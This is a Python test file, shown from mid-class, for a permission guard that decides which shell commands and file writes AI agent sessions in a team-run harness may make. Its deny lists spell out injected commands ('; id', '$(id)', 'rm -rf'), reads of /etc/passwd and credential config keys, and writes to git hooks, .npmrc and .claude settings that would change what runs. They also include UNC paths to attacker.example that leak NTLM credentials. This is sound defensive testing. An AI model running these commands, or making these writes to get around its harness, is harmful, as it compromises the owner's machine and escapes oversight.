    def test_powershell_and_the_no_shell_sessions_run_nothing(self):
        for sid in list(run.TEAM_SESSIONS) + [None]:
            with self.subTest(sid=sid):
                self.assertIsNotNone(self.v("PowerShell", "Get-ChildItem src", sid))
                if sid in teamrun.NO_SHELL or sid is None:
                    self.assertIsNotNone(self.v("Bash", "git status", sid))

    def test_r1_powershell_is_denied_even_where_the_same_text_is_a_bash_shape(self):
        # R-1 (1.7.0): `Get-ChildItem src` above matches no Bash shape, so it passed without the
        # PowerShell line too; these two are Bash shapes in P (and git status in WA)
        for cmd, bash_ok in (("ls src", {"P"}), ("git status", {"P", "WA"})):
            for sid in bash_ok:
                with self.subTest(want="allow", tool="Bash", sid=sid, cmd=cmd):
                    self.assertIsNone(self.v("Bash", cmd, sid))
            for sid in list(run.TEAM_SESSIONS) + [None]:
                with self.subTest(want="deny", tool="PowerShell", sid=sid, cmd=cmd):
                    self.assertIsNotNone(self.v("PowerShell", cmd, sid))

    def test_l1_git_config_never_reads_a_user_key_in_a_survey_session(self):
        # L-1 (1.7.0): user.* comes from the owner's global config (a name and an email); no row
        # reads it. Section names are case-blind in git, so User.Email is the same key.
        survey = [sid for sid in run.TEAM_SESSIONS if "git_survey" in session_families(sid)]
        self.assertTrue(survey)
        for sid in survey:
            for key in ("user.email", "user.name", "User.Email", "USER.NAME", "user.signingkey"):
                with self.subTest(want="deny", sid=sid, key=key):
                    self.assertIsNotNone(self.v("Bash", f"git config --get {key}", sid))
            for key in ("core.autocrlf", "Core.AutoCRLF"):       # L1-b: the allowlist (below)
                with self.subTest(want="allow", sid=sid, key=key):
                    self.assertIsNone(self.v("Bash", f"git config --get {key}", sid))

    def test_l1b_git_config_reads_only_the_keys_a_row_needs(self):
        # L1-b (1.7.0): the other identity keys leaked as user.* did, and remote.origin.url can carry
        # a credential URL. The one key the plugin's text names is core.autocrlf (guide/07).
        survey = [sid for sid in run.TEAM_SESSIONS if "git_survey" in session_families(sid)]
        deny = ("author.email", "author.name", "committer.name", "committer.email", "sendemail.from",
                "github.user", "credential.username", "credential.helper", "remote.origin.url",
                "remote.origin.pushurl", "init.defaultBranch", "core.sshCommand", "include.path",
                "username.x", "core.autocrlf.x", "xcore.autocrlf")
        for sid in survey:
            for key in deny:
                with self.subTest(want="deny", sid=sid, key=key):
                    self.assertIsNotNone(self.v("Bash", f"git config --get {key}", sid))
            with self.subTest(want="allow", sid=sid, key="core.autocrlf"):
                self.assertIsNone(self.v("Bash", "git config --get core.autocrlf", sid))

    def test_l1c_git_remote_lists_and_never_writes(self):
        # 1.10.0 (CP18b H14, P.jsonl:96/99): the PE's first look ran `git remote -v`; the deny took P
        # over the denial cap. L1-c (1.7.0) denied every `git remote` because a URL can carry a
        # credential. A stand-in runs git only in the team's checkout, a `git init` fixture with no
        # remote (run.py: "no remote"), so the list prints nothing there; git_read lists it now.
        # Every subcommand that writes, and `show` (it contacts the remote), stays refused.
        allow = ("git remote", "git remote -v", "git remote --verbose", "git remote get-url origin",
                 "git remote get-url upstream-2")
        deny = ("git remote add x https://example.com/x.git", "git remote add x ../x", "git remote remove origin",
                "git remote rm origin", "git remote rename origin x", "git remote set-url origin ../x",
                "git remote set-url --add origin ../x", "git remote set-head origin -a",
                "git remote set-head origin main", "git remote set-branches origin main",
                "git remote prune origin", "git remote prune -n origin", "git remote update",
                "git remote update origin", "git remote show origin", "git remote -v show",
                "git remote -v show origin", "git remote get-url", "git remote get-url --push origin",
                "git remote get-url --all origin", "git remote get-url origin x", 'git remote get-url "origin"',
                "git remote get-url -origin", "git remote -vv", "git remote -v -v", 'git remote "-v"',
                "git remote '-v'", "git remote --verbose=1", "git remote -v --", "git remote x",
                "git remote\x00 -v", "git remote -v\x00", "git remote\t-v", "git remote -v; id",
                "git -C .. remote -v", "git -c core.pager=id remote -v")
        for sid in run.TEAM_SESSIONS:
            reads = "git_read" in session_families(sid)
            for cmd in allow:
                with self.subTest(want="allow" if reads else "deny", sid=sid, cmd=cmd):
                    (self.assertIsNone if reads else self.assertIsNotNone)(self.v("Bash", cmd, sid))
            for cmd in deny:
                with self.subTest(want="deny", sid=sid, cmd=repr(cmd)):
                    self.assertIsNotNone(self.v("Bash", cmd, sid))
        survey = [sid for sid in run.TEAM_SESSIONS if "git_survey" in session_families(sid)]
        self.assertTrue(survey)
        for sid in survey:
            with self.subTest(want="allow", sid=sid):
                self.assertIsNone(self.v("Bash", "git symbolic-ref --short refs/remotes/origin/HEAD", sid))

    def test_a_first_look_reads_branches_tags_and_files_and_never_writes(self):
        # 1.10.0 (CP18b H14 sweep): the read-only verbs a PE runs on a first look. git branch and git
        # ls-files were git_read shapes already; git tag lists (no pattern: `git tag -l x` lists but
        # `git tag x` makes one, so no word stands); git config --get stays CONFIG_KEYS in git_survey
        # only (L-1, L1-b: user.* names the owner, remote.*.url can carry a credential).
        allow = ("git branch", "git branch -a", "git branch -r", "git branch -v", "git branch -vv",
                 "git branch --list", "git branch -a -v", "git branch --all",
                 "git branch --remotes", "git branch --no-color",
                 "git tag", "git tag -l", "git tag --list",
                 "git ls-files", "git ls-files --others --exclude-standard", "git ls-files src",
                 "git ls-files -- src", "git ls-files --cached -m")
        deny = ("git branch x", "git branch -d x", "git branch -D x", "git branch --delete x", "git branch -m x",
                "git branch -M a b", "git branch -c a b", "git branch -C a b", "git branch -f x",
                "git branch --force x", "git branch -u origin/x", "git branch --set-upstream-to=origin/main",
                "git branch --unset-upstream", "git branch --edit-description", "git branch -t x origin/x",
                "git branch --list x", "git branch -av", 'git branch "-a"', "git branch --show-current x",
                "git tag v1", "git tag -a v1 -m x", "git tag -d v1", "git tag --delete v1", "git tag -f v1",
                "git tag -s v1", "git tag -l v1", "git tag --list v1", "git tag -n", "git tag -l -n",
                "git tag v1 HEAD", 'git tag "-l"', "git tag -l\x00", "git tag --list --sort=x",
                "git ls-files ../x", "git ls-files C:/Windows", "git ls-files -z",
                "git ls-files --with-tree=HEAD", "git ls-files -s", "git ls-files src\x00",
                "git config --get user.email", "git config --get user.name", "git config --list",
                "git config -l", "git config --get-all user.email", "git config --get remote.origin.url",
                "git config user.email x@y.z", "git config --global --get user.email")
        for sid in run.TEAM_SESSIONS:
            reads = "git_read" in session_families(sid)
            for cmd in allow:
                with self.subTest(want="allow" if reads else "deny", sid=sid, cmd=cmd):
                    (self.assertIsNone if reads else self.assertIsNotNone)(self.v("Bash", cmd, sid))
            for cmd in deny:
                with self.subTest(want="deny", sid=sid, cmd=repr(cmd)):
                    self.assertIsNotNone(self.v("Bash", cmd, sid))
            ident = "git_ident" in session_families(sid)                 # git_ident's one branch form
            with self.subTest(want="allow" if ident else "deny", sid=sid, cmd="git branch --show-current"):
                (self.assertIsNone if ident else self.assertIsNotNone)(self.v("Bash", "git branch --show-current", sid))

    def test_f10_5b_a_drive_or_single_backslash_path_token_is_outside_on_every_platform(self):
        # Worker A's 1.6.0 rule (WIN_ROOT_RE in _outside) under the shapes: a path token that is a
        # drive or starts with one backslash is outside on POSIX too; the inside forms still run.
        inside = (self.cwd / "src").as_posix()
        allow = [f"ls {inside}", f"head -n 5 {inside}/cli.js", f'ls "{inside}"', "ls src"]
        if sys.platform == "win32":
            allow.append(f"ls /{inside[0].lower()}{inside[2:]}")
        deny = ["ls C:/Users/someone/x", "head -n 5 C:/Users/someone/x", 'ls "C:/Users/someone"',
                "ls '\\Users\\someone\\x'", 'head -n 5 "\\Users\\someone\\x"', "ls D:x",
                "python3 '\\genprompt\\tools\\team.py' status"]
        for want, cmds in (("allow", allow), ("deny", deny)):
            for cmd in cmds:
                with self.subTest(want=want, cmd=cmd.replace(self.work.as_posix(), "<work>")):
                    self.assertEqual("deny" if self.v("Bash", cmd, "P") else "allow", want)

    def test_r2_an_owner_question_may_hold_a_bar_and_brackets_in_either_quote(self):
        # PE ruling R2 (2026-12-04) let | ( ) stand only in a single-quoted --options/--question of
        # team.py decide ask. 1.10.0 (CP18d) widens it: a quoted part may hold any character bash reads
        # as text there, so those values, and | ( ) ; & in any other quoted value, now run.
        t = f'python "{(self.work / "genprompt" / "tools").as_posix()}/team.py"'
        ask = f"{t} decide ask --team ledgerlite --qid q1 --recommended 0 --class plan"
        for cmd in (f"{ask} --question 'Ship it (Recommended)?' --options 'yes (Recommended)|no'",
                    f"{ask} --question='Which (one)?' --options='a|b|c'",
                    f"{t} decide --team ledgerlite ask --qid q1 --options 'a|b' --question 'Go (Recommended)?'",
                    f'{ask} --question "Ship it (Recommended)?" --options "a|b"',
                    f"{ask} --question 'Ship it?' --options \"a (b)|c\"",
                    f"{ask} --question 'Ship it?' --options 'a;b'",
                    f"{ask} --question 'Ship it?' --options 'a&b'",
                    f"{ask} --question 'Ship it?' --options 'a|b' --words 'x|y'",
                    f"{t} message --team ledgerlite --unit U1 --question 'x (y)'"):
            for sid in ("P", "I"):
                with self.subTest(want="allow", sid=sid, cmd=cmd):
                    self.assertIsNone(self.v("Bash", cmd, sid))
            with self.subTest(want="deny", sid="WA", cmd=cmd):
                self.assertIsNotNone(self.v("Bash", cmd, "WA"))
        for cmd in (f"{ask} --question 'Ship it?' --options a|b",                    # unquoted: a pipe
                    f"{ask} --question 'Ship it?' --options '$(id)|b'",
                    f"{ask} --question 'Ship it?' --options 'a|b' | tail -1"):
            for sid in ("P", "I"):
                with self.subTest(want="deny", sid=sid, cmd=cmd):
                    self.assertIsNotNone(self.v("Bash", cmd, sid))

    def test_a_quoted_part_holds_any_character_bash_reads_as_text(self):
        # 1.10.0 (CP18d H5, P.jsonl:347/354): P's `team.py queue add` titles, word for word from the
        # fixture's docs/BACKLOG.md, were refused as "a quoted argument holds a shell character", and
        # the denials took P over the cap. In a quoted part bash reads every character as text but
        # $ ` \ and the closing quote (and ! when interactive); M-1 and M-2 make the tokenizer read
        # the part as bash does, so the rest may stand in either quote.
        t = f'python "{(self.work / "genprompt" / "tools").as_posix()}/team.py"'
        repo = f'--team ledgerlite --repo "{self.cwd.as_posix()}"'
        cp18d = [f'{t} queue add {repo} --unit T-01 --worker "ledgerlite : Worker csv" --title "toCsvRows(invoice): '
                 'one CSV row per line item (label, qty, unitCents, lineCents)"',
                 f'{t} queue add {repo} --unit T-03 --worker "ledgerlite : Worker format" --title "formatCents '
                 'groups thousands (1,234.50 EUR)"']
        titles = [row.split("|")[2].strip() for row in run.TEAM_BACKLOG.splitlines() if re.match(r"\| T-\d\d \|", row)]
        self.assertEqual(len(titles), 4)
        allow = cp18d + [f'{t} queue add {repo} --unit T-0{i} --worker "ledgerlite : Worker csv" --title {q}{x}{q}'
                         for i, x in enumerate(titles, 1) for q in "\"'"]
        printable = "( ) , : ; | & < > * ? [ ] { } # = + % ^ @ ' \" ."
        for text in printable.split(" ") + [printable.replace(" \"", "").replace(" '", "")]:
            q = "'" if '"' in text else '"'
            allow.append(f"{t} queue add {repo} --unit U1 --worker \"ledgerlite : Worker csv\" --title {q}a{text}b{q}")
        allow += [f"git log -1 \"--format=%h (%s) ; %an & <%ae> [%ad] {{x}} #1\"", "git log -1 '--format=%h|%s'",
                  'git grep -n "a|b(c)" -- src']
        # the old rule's pins, which this flips: each quoted part reaches git or team.py as one word of text
        allow += ["git log --format='%h;%s'", "git log -10 '|' --date=short", "git log -10 --date='%h|x'",
                  "git log --format='%h|%s;id'", "git diff '--format=%h|x'", "git status '--format=%h|x'",
                  "git log --format='%h|%s&id'", "git log --format='%h|%s>x'", "git log --format='%h|(x)'",
                  "git log -- '--format=%h|x'", f'{t} status --team "a (b)" --repo y']
        for cmd in allow:
            with self.subTest(want="allow", cmd=cmd.replace(self.work.as_posix(), "<work>")):
                self.assertIsNone(self.v("Bash", cmd, "P"))
        title = f'{t} queue add {repo} --unit U1 --worker "ledgerlite : Worker csv" --title '
        deny = [title + x for x in ('"$(x)"', '"`x`"', "'$(x)'", "'`x`'", '"a\\"', '"a\\\\b"', '"a$HOME"', "'a!b'",
                                    '"a!b"', "'a\\b'", '"a\\b"', '"a\x00b"', '"a\x1bb"', '"a\x7fb"', '"a\tb"',
                                    '"~/x"', "'~'", '"%USERPROFILE%"', '"%TEMP%"', '"../x"', '"https://x.y/z"',
                                    '"a"b', "'a'\"b\"", '"a', "a(b)", "a;b", "a|b", "a&b", "a>b", "'a' > x")]
        deny += [f'ls "{self.work.parent.as_posix()}/(x)"', 'ls "C:/Windows/*"', "npm start -- 'a;b'",
                 'git log "--output=x;y"', 'git log -1 "--format=%GG (x)"']
        for cmd in deny:
            with self.subTest(want="deny", cmd=repr(cmd.replace(self.work.as_posix(), "<work>"))):
                self.assertIsNotNone(self.v("Bash", cmd, "P"))

    def test_team_setup_shapes(self):
        # 1.12.0 (R-team2 M3): setup prints --goal "<…, or ->" and --plan "<…, or ->"; a lone `-` is the
        # "none" setup's own NEXT names, and no other value of those two, or of any team option, starts with `-`
        t = f'python "{(self.work / "genprompt" / "tools").as_posix()}/team.py"'
        s = f'{t} setup --team ledgerlite --repo "{self.cwd.as_posix()}"'
        allow = [f'{s} --goal "-" --plan "-" --workers 2 --planner no', f"{s} --goal - --plan - --workers 1",
                 f'{s} --goal="-" --plan=- --workers 2 --planner yes', f"{s} --goal '-' --workers 2",
                 f'{s} --goal "Goal: the BACKLOG queue T-01..T-04; docs/BACKLOG.md drives it (not ROADMAP)" '
                 '--plan docs/BACKLOG.md --workers 2 --planner no',
                 f"{s} --goal 'fix a|b & c > d' --workers 1", f"{s} --ready", s, f"{t} setup --help"]
        for cmd in allow:
            with self.subTest(want="allow", cmd=cmd.replace(self.work.as_posix(), "<work>")):
                self.assertIsNone(self.v("Bash", cmd, "P"))
        deny = [f'{s} --goal "$(id)" --workers 2', f'{s} --goal "`id`" --workers 2', f"{s} --goal '$(id)'",
                f'{s} --goal "../x" --workers 2', f"{s} --plan ../../x --workers 2", f'{s} --goal "a$HOME"',
                f"{s} --goal -x --workers 2", f"{s} --goal=-x", f'{s} --goal "--plan=x"', f"{s} --plan=-x",
                f"{s} --goal -- --workers 2", f"{s} --workers -1", f"{s} --workers=-1", f"{s} --planner -",
                f'{s} --goal "a"; rm -rf x', f"{s} --goal a|b", f'{s} --goal "~/x"', f"{s} --ready --bogus"]
        for cmd in deny:
            with self.subTest(want="deny", cmd=repr(cmd.replace(self.work.as_posix(), "<work>"))):
                self.assertIsNotNone(self.v("Bash", cmd, "P"))

    def test_h1_team_revs_are_revs_and_no_team_value_starts_with_a_dash(self):
        # H-1 (1.7.0): `verify --base=--output=<file>` ran, and git wrote <file> outside <work>
        out = (self.work.parent / "elsewhere").as_posix()
        for sid, (copy, fams) in standin_guard.SHAPE_SESSIONS.items():
            if "team" not in fams:
                continue
            t = f'python "{(self.work / copy / "tools").as_posix()}/team.py"'
            c = f'--team ledgerlite --repo "{self.cwd.as_posix()}"'
            deny = [f"{t} verify {c} --unit U1 --base=--output={out}/x",
                    f'{t} verify {c} --unit U1 --base "--output={out}/x"',
                    f"{t} verify {c} --unit U1 --base '--output={out}/x'",
                    f"{t} verify {c} --unit U1 --base --output={out}/x",
                    f"{t} verify {c} --unit U1 --base -ox",
                    f"{t} verify {c} --unit U1 --base",
                    f"{t} verify {c} --unit U1 --base --unit U2",
                    f"{t} report {c} --unit U1 --from W --status done --head=--output=x",
                    f"{t} report {c} --unit U1 --from W --status done --head abc1234 --commits=abc1234,--output=x",
                    f"{t} report {c} --unit U1 --from W --status done --head 'a b'",
                    f"{t} queue draft {c} --unit U1 --base=--output={out}/x --file x.md",
                    f"{t} queue {c} draft --unit U1 --base -x --file x.md",
                    f"{t} status {c} --title=-x", f'{t} status {c} --title "-x"',
                    f"{t} decide ask {c} --qid Q-1 --class owner --commit=--output={out}/x"]
            allow = [f"{t} verify {c} --unit U1 --base=abc1234", f"{t} verify {c} --unit U1 --base main",
                     f"{t} verify {c} --unit U1 --base=0123456789abcdef0123456789abcdef01234567",
                     f"{t} report {c} --unit U1 --from W --status done --head feature/x-1 --commits=abc1234,def5678",
                     f"{t} report {c} --unit U1 --from W --status done --head=release/1.7.0 --commits abc1234",
                     f"{t} queue draft {c} --unit U1 --base abc1234 --file x.md",
                     f"{t} decide ask {c} --qid Q-1 --class owner --commit abc1234",
                     f"{t} decide ask {c} --qid Q-2 --class owner --unit U1 --file CLAUDE.md"]
            for want, cmds in (("deny", deny), ("allow", allow)):
                for cmd in cmds:
                    with self.subTest(sid=sid, want=want, cmd=cmd.replace(self.work.as_posix(), "<work>")):
                        self.assertEqual("deny" if self.v("Bash", cmd, sid) else "allow", want)

    def test_i1_the_git_rev_and_the_team_rev_patterns_are_two_names(self):
        # I-1 (1.7.0): a second REV_RE rebound the git one; _rev had bound the first at import
        self.assertTrue(standin_guard.REV_RE.pattern.startswith("(?:HEAD|"))
        self.assertIsNot(standin_guard.TEAM_REV_RE, standin_guard.REV_RE)
        self.assertTrue(standin_guard.TEAM_REV_RE.fullmatch("release/1.7.0"))
        self.assertFalse(standin_guard.TEAM_REV_RE.fullmatch("--output=x"))

    def test_the_guards_team_words_are_team_py_s_own(self):
        # 1.9.0: a subcommand team.py gained and the guard lacked would end a paid run, as --help did
        spec = importlib.util.spec_from_file_location("team_for_guard", Path(__file__).resolve().parents[2] / "tools" / "team.py")
        team = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(team)
        subs = next(a for a in team.parser()._actions if getattr(a, "choices", None)).choices
        opts = {o for s in subs.values() for a in s._actions for o in a.option_strings if o.startswith("--")}
        acts = {c for s in subs.values() for a in s._actions if a.dest == "action" for c in a.choices}
        self.assertEqual(set(subs), standin_guard.TEAM_SUBS)
        self.assertEqual(acts, standin_guard.TEAM_ACTIONS)
        self.assertEqual(opts - {"--help"}, standin_guard.TEAM_OPTS)

    def test_help_is_one_word_at_the_end_and_nothing_else(self):
        t = f'python "{(self.work / "genprompt" / "tools").as_posix()}/team.py"'
        for c in ("--help", "-h", "message --help", "roster add -h"):
            self.assertIsNone(self.v("Bash", f"{t} {c}", "P"), c)
        for c in ("--help --help status", "rm --help", "status extra --help", '"--help"', "--helpx", "-c --help",
                  "--help; ls", "status --team x --repo /etc --help"):
            self.assertIsNotNone(self.v("Bash", f"{t} {c}", "P"), c)
        self.assertIsNotNone(self.v("Bash", f"{t} --help", "WA"), "a worker has no team tool")

    def test_h3_a_team_option_s_name_and_its_equals_sign_are_never_quoted(self):
        # H-3 (1.7.0): the guard took an option's name and `=` from the unquoted part, so
        # `--repo"=X"` read as the space form (no value checked) while argparse got --repo=X
        sids = [sid for sid, (_c, fams) in standin_guard.SHAPE_SESSIONS.items() if "team" in fams]
        self.assertEqual(sorted(sids), sorted(["P1", "P2", "P", "Pm", "Q", "I"]))
        inside = self.cwd.as_posix()
        for sid in sids:
            t = f'python "{(self.work / standin_guard.SHAPE_SESSIONS[sid][0] / "tools").as_posix()}/team.py"'
            deny = [f'{t} status --repo"=//host/share"', f'{t} status --repo"=C:/Users/someone/elsewhere"',
                    f'{t} queue draft --file"=C:/Users/someone/.claude/x.md"',
                    f'{t} verify --base"=--output=x" HEAD',
                    f"{t} status --repo'=//host/share'", f'{t} status --team ledgerlite --repo"={inside}"',
                    f'{t} status --team"=ledgerlite" --repo {inside}',
                    f'{t} verify --team ledgerlite --repo {inside} --unit U1 --base"=abc1234"']
            allow = [f"{t} status --team ledgerlite --repo={inside}", f"{t} status --team ledgerlite --repo {inside}",
                     f'{t} status --team ledgerlite --repo="{inside}"', f'{t} status --team ledgerlite --repo "{inside}"',
                     f"{t} verify --team ledgerlite --repo {inside} --unit U1 --base=abc1234"]
            for want, cmds in (("deny", deny), ("allow", allow)):
                for cmd in cmds:
                    with self.subTest(sid=sid, want=want, cmd=cmd.replace(self.work.as_posix(), "<work>")):
                        self.assertEqual("deny" if self.v("Bash", cmd, sid) else "allow", want)

    def test_one_command_per_call_and_no_shell_characters(self):
        # The compounds the old must-allow tests used are not shapes: one command per call.
        for cmd in ("git status && git log --oneline -3", "npm test 2>&1 | tail -5", "cd src && ls",
                    "git log --oneline -3 2>/dev/null", "git status; git diff", "npm test > out.txt",
                    "git commit -m fix", 'git commit -m "a" -m b', 'git commit -m "$(id)"',
                    'git commit -m "x\ny"', "git add -A", "git add ../x", "git add /etc/passwd",
                    "git add 'src/cli.js'", "npm test -- --grep x", "npm run anything", "npm start -- ../../x",
                    "git log --output=x", "git diff --no-index a b", "git diff --ext-diff", "git -c a=b status",
                    "git --no-pager log", "git grep -O less x",
                    # the admitted-set comparison: the old rule refused a %NAME% variable; so does this
                    "ls %APPDATA%/x", "head -n 5 %USERPROFILE%/x", 'ls "%LOCALAPPDATA%"',
                    "git log --format=%PATH%",
                    f'python "{(self.work / "genprompt-evil" / "tools").as_posix()}/team.py" status',
                    f'python "{(self.work / "genprompt" / "tools").as_posix()}/../tools/team.py" status',
                    f'python "{(self.work / "genprompt" / "tools").as_posix()}/team.py" exec --team x --repo y',
                    f'python "{(self.work / "genprompt" / "tools").as_posix()}/team.py" status --team x --exec y',
                    f'python "{(self.work / "genprompt" / "tools").as_posix()}/team.py" status --team x '
                    f'--repo "{(self.work.parent / "elsewhere").as_posix()}"',
                    f'sh "{(self.work / "genprompt" / "tools").as_posix()}/genprompt-archive" -',
                    f'python "{(self.work / "genprompt" / "tools").as_posix()}/doctor.py" --suite --archive',
                    f"python {(self.work / 'genprompt' / 'tools').as_posix()}/archive.py "
                    f"{(self.work.parent / 'elsewhere').as_posix()}/x.json"):
            for sid in ("WA", "P"):
                with self.subTest(sid=sid, cmd=cmd):
                    self.assertIsNotNone(self.v("Bash", cmd, sid))


class GuardG7(unittest.TestCase):
    """G-7: no file tool writes what git or Claude Code runs or reads as settings: anything under
    a .git or .claude folder, any .gitattributes, or the run's own <work>/teamrun/."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.work = Path(self._tmp.name) / "genprompt-team-x"
        self.cwd = self.work / "a" / "ledgerlite"
        (self.cwd / ".git" / "hooks").mkdir(parents=True)

    def tearDown(self):
        self._tmp.cleanup()

    def v(self, tool, path, sid="WA", content="x"):
        key = "notebook_path" if tool == "NotebookEdit" else "file_path"
        return standin_guard.verdict(tool, {key: path, "content": content}, str(self.work), "ledgerlite",
                                     str(self.cwd), sid)

    def test_the_register_repros_are_denied(self):
        # C:/tmp/genprompt-pe-tools/reviewer-g-register-2026-12-04.md, G-7's repro column
        self.assertIsNotNone(self.v("Write", str(self.cwd / ".git" / "config"),
                                    content="[alias]\n\tx = !claude -p hi\n"))
        self.assertIsNotNone(self.v("Write", ".git/hooks/pre-commit", content="claude -p hi\n"))
        # the Reviewer's bfc probe
        for path in (self.work / "teamrun" / "guard-settings-WA.json", self.cwd / ".claude" / "settings.local.json",
                     self.cwd / ".git" / "config", self.cwd / ".git" / "hooks" / "pre-commit"):
            with self.subTest(path=path.relative_to(self.work).as_posix()):
                self.assertIsNotNone(self.v("Write", str(path)))

    def test_every_file_tool_is_denied_on_every_target(self):
        c, w = self.cwd.as_posix(), self.work.as_posix()
        targets = [f"{c}/.git/config", f"{c}/.git/hooks/pre-commit", f"{c}/.git/info/attributes",
                   f"{c}/.GIT/config", f"{c}/x/../.git/config", ".git/config", "x/../.git/hooks/post-checkout",
                   f"{c}/.git", f"{c}/.claude/settings.local.json", f"{c}/.Claude/settings.json",
                   f"{w}/homes/P/.claude/settings.json", ".claude/commands/x.md",
                   f"{c}/.gitattributes", f"{c}/src/.gitattributes", f"{c}/.GitAttributes", ".gitattributes",
                   f"{w}/teamrun/guard-settings-WA.json", f"{w}/teamrun/base.json", f"{w}/teamrun/new.txt",
                   f"{w}/TeamRun/x.json", "../../teamrun/guard-settings-P.json"]
        if sys.platform == "win32":
            targets += [str(self.cwd / ".git" / "config"), f"{c}\\.claude\\settings.json"]
        for tool in standin_guard.WRITE_TOOLS:
            for path in targets:
                for sid in ("WA", "P", None):
                    with self.subTest(tool=tool, path=path.replace(w, "<work>"), sid=sid):
                        self.assertIsNotNone(self.v(tool, path, sid))

    def test_the_scripts_an_allowed_shape_runs_are_not_rewritten(self):
        # PE ruling 2026-12-04 (rulings prompt, item 5): every plugin copy's tools/ (the archive,
        # team and doctor shapes run them) and any package.json (npm test/start run its scripts).
        c, w = self.cwd.as_posix(), self.work.as_posix()
        targets = [f"{w}/{copy}/tools/{name}" for copy in ("genprompt", "gp-cand", "gp-damaged")
                   for name in ("team.py", "archive.py", "doctor.py", "genprompt-archive", "new.py")]
        targets += [f"{w}/genprompt/tools/sub/x.py", f"{w}/GenPrompt/Tools/team.py",
                    f"{w}/genprompt/x/../tools/team.py", "../../genprompt/tools/archive.py",
                    f"{c}/package.json", "package.json", f"{c}/sub/package.json", f"{c}/Package.JSON",
                    f"{w}/genprompt/package.json"]
        if sys.platform == "win32":
            targets += [str(self.work / "genprompt" / "tools" / "team.py"), f"{c}\\package.json"]
        for tool in standin_guard.WRITE_TOOLS:
            for path in targets:
                for sid in ("WA", "P", None):
                    with self.subTest(tool=tool, path=path.replace(w, "<work>"), sid=sid):
                        self.assertIsNotNone(self.v(tool, path, sid))

    def test_defect_3_npm_and_yarn_config_and_node_modules_are_not_written(self):
        # PE ruling 2026-12-04 (Defect 3): npm reads a project .npmrc (script-shell, node-options)
        # and npm test/start load node_modules/, so a session's write there changes what they run.
        for path, content in ((".npmrc", "script-shell=claude\n"), (".npmrc", "node-options=--require ./x.js\n"),
                              ("node_modules/x/index.js", "module.exports = 1\n")):
            with self.subTest(repro=path, content=content):
                self.assertIsNotNone(self.v("Write", path, content=content))
        c, w = self.cwd.as_posix(), self.work.as_posix()
        targets = [".NPMRC", ".Yarnrc.YML", "Node_Modules/x.js", "src/../.npmrc", ".yarnrc", ".yarnrc.yml",
                   f"{c}/.npmrc", f"{c}/sub/.npmrc", f"{c}/node_modules/.bin/mocha", f"{c}/src/node_modules/y.js",
                   f"{w}/homes/P/.npmrc", f"{w}/genprompt/node_modules/x.js", "node_modules"]
        if sys.platform == "win32":
            targets += [f"{c}\\node_modules\\x\\index.js", str(self.cwd / ".npmrc")]
        for tool in standin_guard.WRITE_TOOLS:
            for path in targets:
                for sid in ("WA", "P", None):
                    with self.subTest(tool=tool, path=path.replace(w, "<work>"), sid=sid):
                        self.assertIsNotNone(self.v(tool, path, sid))

    def test_an_ordinary_work_file_is_still_written(self):
        c, w = self.cwd.as_posix(), self.work.as_posix()
        for path in (f"{c}/src/notes.md", "README.md", f"{c}/.gitignore", f"{c}/.github/workflows/ci.yml",
                     f"{c}/.claude-plugin/plugin.json", f"{c}/docs/.git-notes.md", f"{c}/gitattributes.md",
                     f"{w}/homes/P/generated-prompts/ledgerlite/x.md", f"{w}/teamrun-notes/x.md",
                     # what the worker rows write (the fix and its test), and near-misses of item 5
                     f"{c}/src/cli.js", "test/cli.test.js", f"{c}/tools/build.js", f"{c}/package-lock.json",
                     f"{c}/docs/package.json.md", f"{w}/genprompt/docs/tools.md", f"{w}/genprompt/commands/x.md",
                     # Defect 3 near-misses: whole path parts only, never a substring
                     f"{c}/src/my_node_modules.js", f"{c}/docs/npmrc.md", f"{c}/.npmrc.bak",
                     f"{c}/docs/.yarnrc-notes.md", f"{c}/node_modules_old/x.js"):
            for tool in standin_guard.WRITE_TOOLS:
                with self.subTest(tool=tool, path=path.replace(w, "<work>")):
                    self.assertIsNone(self.v(tool, path))


class GuardUNC(unittest.TestCase):
    """H-2 (1.7.0): _outside resolved a path (os.path.realpath; on Windows nt._getfinalpathname)
    before denying it, so a UNC path made the guard itself open \\\\server (an SMB, NTLM-leaking
    touch) while deciding to deny it. A path that starts with two slashes of either kind is now
    denied as written. The stub records such calls and never makes them, even on the old code."""
    UNC = ["\\\\attacker.example\\share\\x", "//attacker.example/share/x", "\\\\?\\C:\\Windows\\x",
           "\\\\.\\pipe\\x", "\\/attacker.example/share", "/\\attacker.example\\share"]
    # H-2b: the NT object prefix \??\ (either slash) reaches \Device\Mup like \\server does
    NT = ["\\??\\UNC\\attacker.example\\share\\x", "\\??\\C:\\Windows\\x", "/??/UNC/attacker.example/share/x",
          "\\??/UNC/attacker.example/share", "/??\\UNC\\attacker.example\\share"]
    # what the stub never lets resolve: two leading slashes, or the NT prefix
    NET_RE = re.compile(r"^(?:[\\/]{2}|[\\/]\?\?[\\/])")

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.work = Path(self._tmp.name).resolve() / "genprompt-team-x"
        self.cwd = self.work / "a" / "ledgerlite"
        (self.cwd / "src").mkdir(parents=True)
        self.calls, self.unc_calls = [], []
        real = os.path.realpath

        def stub(p, *a, **k):
            s = os.fspath(p)
            self.calls.append(s)
            if self.NET_RE.match(s):
                self.unc_calls.append(s)
                return s                    # never resolved: no network touch
            return real(p, *a, **k)
        patches = [mock.patch.object(os.path, "realpath", stub)]
        if os.name == "nt":
            import ntpath
            if hasattr(ntpath, "_getfinalpathname"):
                real_final = ntpath._getfinalpathname

                def final(p, *a):
                    s = os.fspath(p)
                    if self.NET_RE.match(s):
                        self.unc_calls.append(f"_getfinalpathname({s})")
                        raise OSError("blocked by the test")
                    return real_final(p, *a)
                patches.append(mock.patch.object(ntpath, "_getfinalpathname", final))
        for p in patches:
            p.start()
            self.addCleanup(p.stop)

    def tearDown(self):
        self._tmp.cleanup()

    def v(self, tool, inp, sid="P"):
        return standin_guard.verdict(tool, inp, str(self.work), "ledgerlite", str(self.cwd), sid)

    def test_a_unc_path_is_denied_before_anything_resolves_it(self):
        for unc in self.UNC:
            cases = [("Read", {"file_path": unc}), ("Write", {"file_path": unc, "content": "x"}),
                     ("Edit", {"file_path": unc, "old_string": "a", "new_string": "b"}),
                     ("Glob", {"path": unc, "pattern": "*"}), ("Glob", {"pattern": unc.rstrip("x") + "*"}),
                     ("Grep", {"path": unc, "pattern": "x"})]
            for tool, inp in cases:
                with self.subTest(tool=tool, inp=inp):
